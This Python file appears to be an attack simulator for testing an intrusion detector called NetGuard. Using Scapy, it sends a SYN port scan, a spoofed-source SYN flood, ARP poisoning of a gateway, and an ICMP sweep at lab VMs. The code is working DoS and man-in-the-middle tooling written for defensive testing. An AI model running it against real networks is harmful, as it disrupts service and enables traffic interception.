"""
NetGuard Attack Simulation Scripts
===================================
WARNING: Only run these on YOUR OWN machines / local VMs in an isolated lab.
Simulating attacks on any network without explicit authorization is illegal.

Setup:
    1. Spin up two VMs (e.g. Kali + Ubuntu) on VirtualBox host-only network.
    2. Set TARGET_IP and IFACE to match your lab environment.
    3. Run NetGuard on one machine, this script on the other.

Requirements:
    pip install scapy
    sudo python3 simulations/simulate_attacks.py
"""

import time
import sys
from scapy.all import (
    IP, TCP, ARP, ICMP, Ether,
    RandIP, send, sendp,
    conf
)

# ── CONFIGURATION ─────────────────────────────────────────────────────────────
TARGET_IP  = "192.168.56.101"   # Change to your target VM's IP
GATEWAY_IP = "192.168.56.1"     # Change to your gateway/router IP
IFACE      = "eth0"             # Change to your network interface

conf.verb = 0  # Suppress Scapy output


# ── HELPERS ───────────────────────────────────────────────────────────────────
def banner(title: str):
    print(f"\n{'='*55}")
    print(f"  SIMULATING: {title}")
    print(f"{'='*55}")


# ── 1. PORT SCAN ──────────────────────────────────────────────────────────────
def simulate_port_scan(target: str = TARGET_IP, port_range: range = range(1, 150)):
    """
    Simulates a TCP SYN port scan (like nmap -sS).
    NetGuard should fire a PORT_SCAN alert after ~20 unique ports.
    """
    banner("TCP SYN Port Scan")
    print(f"[*] Scanning ports {port_range.start}–{port_range.stop-1} on {target}")
    for port in port_range:
        send(IP(dst=target) / TCP(dport=port, flags="S"), iface=IFACE)
        time.sleep(0.01)
    print("[+] Port scan complete.\n")


# ── 2. SYN FLOOD ──────────────────────────────────────────────────────────────
def simulate_syn_flood(target: str = TARGET_IP, duration: int = 5):
    """
    Simulates a SYN flood DoS attack with spoofed source IPs.
    NetGuard should fire a SYN_FLOOD CRITICAL alert.
    """
    banner("SYN Flood DoS")
    print(f"[*] Flooding {target}:80 for {duration} seconds with random source IPs...")
    deadline = time.time() + duration
    count = 0
    while time.time() < deadline:
        send(
            IP(src=RandIP(), dst=target) / TCP(dport=80, flags="S"),
            iface=IFACE
        )
        count += 1
    print(f"[+] SYN flood complete. Sent {count} packets.\n")


# ── 3. ARP SPOOFING ───────────────────────────────────────────────────────────
def simulate_arp_spoof(target: str = TARGET_IP, gateway: str = GATEWAY_IP):
    """
    Simulates ARP cache poisoning (MITM attack).
    Sends gratuitous ARP replies claiming gateway's IP with a fake MAC.
    NetGuard should fire an ARP_SPOOF alert.
    """
    banner("ARP Spoofing (MITM)")
    fake_mac = "de:ad:be:ef:00:01"
    print(f"[*] Poisoning ARP cache: {gateway} -> {fake_mac}")
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2,
        psrc=gateway,
        pdst=target,
        hwdst="ff:ff:ff:ff:ff:ff",
        hwsrc=fake_mac
    )
    sendp(pkt, iface=IFACE, count=10, inter=0.2)
    print("[+] ARP spoof packets sent.\n")


# ── 4. ICMP SWEEP ─────────────────────────────────────────────────────────────
def simulate_icmp_sweep(subnet: str = "192.168.56", host_range: range = range(1, 30)):
    """
    Simulates an ICMP ping sweep across a /24 subnet.
    NetGuard should fire an ICMP_SWEEP alert.
    """
    banner("ICMP Ping Sweep")
    print(f"[*] Sweeping {subnet}.{host_range.start}–{host_range.stop-1}")
    for i in host_range:
        send(IP(dst=f"{subnet}.{i}") / ICMP(), iface=IFACE)
        time.sleep(0.05)
    print("[+] ICMP sweep complete.\n")


# ── MAIN ──────────────────────────────────────────────────────────────────────
def main():
    print("\n╔══════════════════════════════════════╗")
    print("║  NetGuard Attack Simulator v1.0      ║")
    print("║  FOR AUTHORIZED TESTING ONLY         ║")
    print("╚══════════════════════════════════════╝")
    print(f"\nTarget IP : {TARGET_IP}")
    print(f"Interface : {IFACE}")
    print("\nStarting in 3 seconds... (Ctrl+C to abort)\n")
    time.sleep(3)

    simulate_port_scan()
    time.sleep(2)

    simulate_arp_spoof()
    time.sleep(2)

    simulate_icmp_sweep()
    time.sleep(2)

    simulate_syn_flood(duration=5)

    print("\n[✓] All simulations complete. Check NetGuard dashboard for alerts.")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Simulation aborted by user.")
        sys.exit(0)
